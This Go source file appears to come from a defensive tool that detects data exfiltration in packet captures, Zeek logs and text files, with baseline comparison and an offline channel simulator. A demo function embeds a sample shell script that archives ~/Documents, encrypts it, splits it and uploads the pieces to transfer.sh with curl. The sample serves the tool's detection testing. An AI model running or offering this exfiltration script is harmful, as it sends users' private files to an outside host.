package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

// ====================================================================
//  ANALYSIS DRIVER (auto-detects input type)
// ====================================================================

type analysis struct {
	Report  Report
	Summary *TrafficSummary
	Traffic bool
	Notes   []string // baseline learn / compare messages
}

// analyzePaths loads every input: captures / Zeek logs / flow CSVs are merged
// into one traffic model; anything else goes through the indicator scanner.
func analyzePaths(paths []string) (analysis, error) {
	td := newTraffic()
	var textFs []Finding
	var names []string
	traffic := false
	for _, p := range paths {
		names = append(names, filepath.Base(p))
		ok, err := td.LoadInput(p)
		if err != nil {
			return analysis{}, fmt.Errorf("%s: %w", p, err)
		}
		if ok {
			traffic = true
			continue
		}
		data, err := os.ReadFile(p)
		if err != nil {
			return analysis{}, err
		}
		textFs = append(textFs, scanIndicators(filepath.Base(p), data)...)
	}
	res := analysis{Traffic: traffic}
	var fs []Finding
	if traffic {
		tf, sum := AnalyzeTraffic(td)
		fs = append(fs, tf...)
		res.Summary = &sum
		prof := profileTraffic(td, sum.chans)
		if baselinePath != "" {
			bl, err := loadBaseline(baselinePath)
			if err != nil {
				return analysis{}, err
			}
			fs = append(fs, compareBaseline(bl, prof, strings.Join(td.sources, ","))...)
			res.Notes = append(res.Notes, fmt.Sprintf("compared with baseline %s (%d hosts, %d capture(s), updated %s)",
				baselinePath, len(bl.Hosts), bl.Captures, bl.Updated))
		}
		if learnPath != "" {
			n, err := learnBaseline(learnPath, prof)
			if err != nil {
				return analysis{}, err
			}
			res.Notes = append(res.Notes, fmt.Sprintf("baseline %s updated: %d host profile(s) from this capture, %d in total",
				learnPath, len(prof), n))
		}
	} else if baselinePath != "" || learnPath != "" {
		res.Notes = append(res.Notes, "baseline options need traffic input (pcap / Zeek / flow CSV)")
	}
	fs = append(fs, textFs...)
	if fs == nil {
		fs = []Finding{}
	}
	mode := "indicator-scan"
	if traffic {
		mode = "traffic"
	}
	res.Report = buildReport(mode, strings.Join(names, ", "), fs)
	if res.Summary != nil {
		res.Report.Traffic = res.Summary.Stats
	}
	return res, nil
}

// printAnalysis renders a traffic / indicator report in the TUI.
func printAnalysis(a analysis) {
	if s := a.Summary; s != nil {
		sectionHeader("Traffic Overview")
		kv("Inputs", strings.Join(s.Sources, ", "))
		if s.Packets > 0 {
			kv("Packets", strconv.Itoa(s.Packets))
		}
		kv("Sessions", fmt.Sprintf("%d (%d egress channels)", s.Sessions, s.EgressChannels))
		kv("DNS queries", strconv.Itoa(s.DNSQueries))
		kv("ICMP flows", strconv.Itoa(s.ICMPFlows))
		if s.Span > 0 {
			kv("Time span", s.Span.Round(time.Second).String())
		}
		kv("Egress volume", humanBytes(s.EgressBytes))
		printStats(s.Stats)
		fmt.Println()
	}
	for _, n := range a.Notes {
		info(n)
	}
	if len(a.Notes) > 0 {
		fmt.Println()
	}
	sectionHeader("Findings")
	rep := a.Report
	if len(rep.Findings) == 0 {
		okMsg("No exfiltration indicators found.")
	} else {
		var rows [][]string
		for _, f := range rep.Findings {
			ev := f.Evidence
			if f.Line > 0 {
				ev = fmt.Sprintf("%s:%d  %s", f.File, f.Line, f.Evidence)
			}
			rows = append(rows, []string{sevLabel(f.Severity), f.RuleID, trunc2(f.Title, 36), f.Technique, trunc2(ev, 44)})
		}
		table([]string{"SEV", "RULE", "FINDING", "MITRE", "WHERE"}, rows)
		fmt.Println()
		n := 0
		for _, f := range rep.Findings {
			if sevRank[strings.ToLower(f.Severity)] < sevRank["medium"] || f.Detail == "" {
				continue
			}
			if n++; n > 12 {
				info("… more in the exported report")
				break
			}
			fmt.Println("  " + col("•", CY) + " " + col(f.Title, W+B) + col("  "+f.Evidence, DIM))
			fmt.Println("    " + col(f.Detail, W))
		}
	}
	fmt.Println()
	gradeLineOut(rep)
}

// ====================================================================
//  SIMULATOR UI
// ====================================================================

func printSim(p simParams, r simResult) {
	sectionHeader("Channel Simulation (offline model — nothing is sent)")
	kv("Channel", p.Channel)
	kv("Data", humanBytes(p.Size))
	kv("Chunk", fmt.Sprintf("%d B per request", p.Chunk))
	kv("Interval", p.Interval.String())
	kv("Requests", strconv.FormatInt(r.Requests, 10))
	kv("On the wire", humanBytes(r.Wire)+fmt.Sprintf("  (%.0f%% overhead)", (float64(r.Wire)/float64(p.Size)-1)*100))
	kv("Duration", r.Duration.Round(time.Second).String())
	fmt.Println()
	var rows [][]string
	caught := false
	for _, ru := range r.Rules {
		v := col("would not fire", GRN)
		when := "-"
		if ru.Fires {
			v = sevLabel(ru.Verdict)
			when = ru.After.Round(time.Second).String()
			caught = true
		}
		rows = append(rows, []string{ru.Rule, v, when, trunc2(ru.Why, 72)})
	}
	table([]string{"DETECTION", "RESULT", "TIME TO ALERT", "WHY"}, rows)
	fmt.Println()
	if caught {
		okMsg("This test would be detected by " + APPNAME + "'s default rules.")
	} else {
		warnMsg("No default rule fires — a detection gap: tune thresholds (--vol-med) or add per-destination")
		warnMsg("aggregation over a longer window before running this test.")
	}
}

func uiSimulate() {
	sectionHeader("Channel Simulator")
	info("Models an authorised exfil test offline and shows which detections it would trip.")
	fmt.Println()
	ch := strings.ToLower(prompt("channel [dns|icmp|https|cloud|ssh] (blank = dns)"))
	if ch == "" {
		ch = "dns"
	}
	sz, err := parseSize(defaultStr(prompt("data size (e.g. 5MB)"), "5MB"))
	if err != nil {
		errMsg(err.Error())
		return
	}
	defChunk := map[string]string{"dns": "120", "icmp": "512", "https": "1048576", "cloud": "4194304", "ssh": "33554432"}[ch]
	chunk, err := parseSize(defaultStr(prompt("bytes per request (blank = "+defChunk+")"), defChunk))
	if err != nil {
		errMsg(err.Error())
		return
	}
	iv, err := time.ParseDuration(defaultStr(prompt("interval between requests (e.g. 1s, 30s)"), "1s"))
	if err != nil {
		errMsg(err.Error())
		return
	}
	p := simParams{Channel: ch, Size: sz, Chunk: int(chunk), Interval: iv}
	r, err := simulate(p)
	if err != nil {
		errMsg(err.Error())
		return
	}
	clear()
	banner()
	printSim(p, r)
}

// ====================================================================
//  DEMO + SELF-TEST
// ====================================================================

func demoAnalysis() analysis {
	td := newTraffic()
	td.ParseCapture("demo.pcap", demoCapture())
	fs, sum := AnalyzeTraffic(td)
	fs = append(fs, scanIndicators("stage.sh", []byte(demoSample()))...)
	sortFindings(fs)
	rep := buildReport("demo", "demo.pcap + stage.sh (synthetic)", fs)
	rep.Traffic = sum.Stats
	return analysis{Report: rep, Summary: &sum, Traffic: true}
}

func demoSample() string {
	return "#!/bin/sh\n# synthetic staging script (lab sample — inert)\n" +
		"tar czf /tmp/.stage/docs.tgz ~/Documents\n" +
		"7z a -pS3cret /tmp/.stage/loot.7z /tmp/.stage/docs.tgz\n" +
		"split -b 2m /tmp/.stage/loot.7z /tmp/.stage/part_\n" +
		"for f in /tmp/.stage/part_*; do curl -s --upload-file \"$f\" https://transfer.sh/; sleep 30; done\n"
}
